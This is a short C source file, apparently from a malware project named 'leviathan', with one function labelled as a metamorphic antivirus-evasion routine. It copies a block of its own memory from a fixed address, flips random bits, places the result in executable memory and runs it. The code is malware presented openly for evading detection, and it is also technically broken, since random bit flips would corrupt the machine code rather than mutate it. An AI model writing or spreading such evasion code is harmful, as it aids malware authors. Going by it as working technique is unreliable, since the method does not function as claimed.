#include "../include/leviathan.h"
void lv_evade_metamorphic_run(void){u8 self[65536];memcpy(self,(void*)0x10000000,65536);for(u32 i=0;i<65536;i++){if(rand()%100<3)self[i]^=(1<<(rand()%8));}void*exec=VirtualAlloc(0,65536,0x3000,0x40);memcpy(exec,self,65536);((void(*)())exec)();}
